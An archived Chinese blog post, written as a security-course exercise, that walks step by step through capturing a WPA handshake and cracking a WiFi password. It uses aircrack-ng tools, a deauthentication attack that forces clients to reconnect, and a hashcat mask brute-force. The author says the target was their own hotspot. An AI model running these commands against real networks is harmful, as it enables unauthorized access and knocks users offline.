---
title: aircrack-ng+hashcat的wifi口令爆破
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/aircrack-ng-wifi
published_at: '2021-11-08'
archived_at: '2026-12-29'
category: 14-hardware-iot-ics
tags:
- Linux
- Misc
summary: 最近的安全学作业，反正都写了，就顺便发了.
license: 版权归原作者所有
content_hash: sha256:7b6ed29865c5848ecc01a3ba1046c6b0f92f76b7c82e76f387f9a256bfade37b
---

> **原文标题**：aircrack-ng+hashcat的wifi口令爆破
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/aircrack-ng-wifi>
> **发布日期**：2021-11-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

最近的安全学作业，反正都写了，就顺便发了.

PS：文章中的每一步都是攻击自己搭建的热点，仅供学习，**请勿擅自攻击别人的wifi**（甩锅

# 正文

## 前提

`aircrack-ng`要能成功爆破其实是有条件的：

1. wifi使用弱口令，或wifi口令在攻击者的爆破字典中；
2. 攻击时wifi信号要足够强，而且有人在连接。

## 环境

在这个文章的实验中，`aircrack-ng`是在Ubuntu18.04（VB虚拟机）中运行的；

获取连接报文后是在Windows10（宿主机）的`hashcat`中进行爆破；

另外由于在虚拟机中，所以连接wifi使用的是usb外接网卡。

## 过程

1. 安装`aircrack-ng`：

   ```sh
   sudo apt install aircrack-ng
   ```
2. 在运行`aircrack-ng`前似乎要关闭一些服务（我是做实验+虚拟机的所以随便关，实际情况的话请考虑是不是真的要关闭这些服务）

   ![](./images/01.webp)

   ```sh
   # sudo service avahi-daemon stop
   sudo systemctl disable avahi-daemon  # think about it!
   sudo airmon-ng check kill
   ```

   因为我是虚拟机外接网卡的，所以还要开个网卡：

   ```sh
   iwconfig  # to get name, e.g. wlx********4f9
   sudo ifconfig wlx********4f9 up
   ```
3. 开启网卡的监听模式：

   ```sh
   sudo airmon-ng start wlx********4f9
   ```

   如果再次`iwconfig`看到网卡名字变成`wlan0mon`的话就是开成功了

   ![](./images/02.webp)
4. 首先`sudo airodump-ng wlan0mon`一下找攻击对象

   ![](./images/03.webp)

   记住`CH`和`BSSID`，然后捕获其连接数据报文，比如：

   ```sh
   # sudo airodump-ng -c <CH> --bssid <BSSID> -w <output_name> wlan0mon
   sudo airodump-ng -c 11 --bssid 2A:**:**:**:**:22 -w ./test wlan0mon
   ```

   ![](./images/04.webp)

   首先要确保被攻击的wifi有用户在使用（即`STATION`下要有东西），然后因为要抓的是连接包，所以需要`aireplay-ng`攻击一下强制用户重连（不然就要慢慢等新用户上线了），记住上面的`BSSID`和`STATION`：

   ```sh
   # sudo aireplay-ng -0 2 -a <BSSID> -c <STATION> wlan0mon
   sudo aireplay-ng -0 2 -a 2A:**:**:**:**:22 -c 24:**:**:**:**:47 wlan0mon
   ```

   如果成功的话就会在`airodump-ng`窗口的右上角显示`WPA handshake`：

   ![](./images/05.webp)

   然后会得到一个`test-01.cap`的数据包
5. 获取连接包后就可以爆破wifi口令了，这里选择使用`hashcat`爆破（因为`hashcat`可以调用显卡），需要先用`cap2hccapx`把`cap`包转成`hashcat`可用的`hccapx`包，`cap2hccapx`可以在[github](https://github.com/hashcat/hashcat-utils/releases/)下载（由于虚拟机不能调显卡，所以后面操作都是在宿主机运行的）：

   ```powershell
   # now in windows!
   # cap2hccapx.exe input.cap output.hccapx
   cap2hccapx.exe test-01.cap test.hccapx
   ```

   ![](./images/06.webp)
6. 然后就可以用`hashcat`愉快地爆破了~~，由于那个wifi是我自己开的，所以知道是8位纯数字，~~于是就直接爆破8位数字了：

   ```powershell
   hashcat64.exe -a 3 -m 2500 path\to\test.hccapx ?d?d?d?d?d?d?d?d
   ```

   爆破用时大概1min+

   ![](./images/07.webp)

# 参考

https://wizardforcel.gitbooks.io/daxueba-kali-linux-tutorial/content/52.html
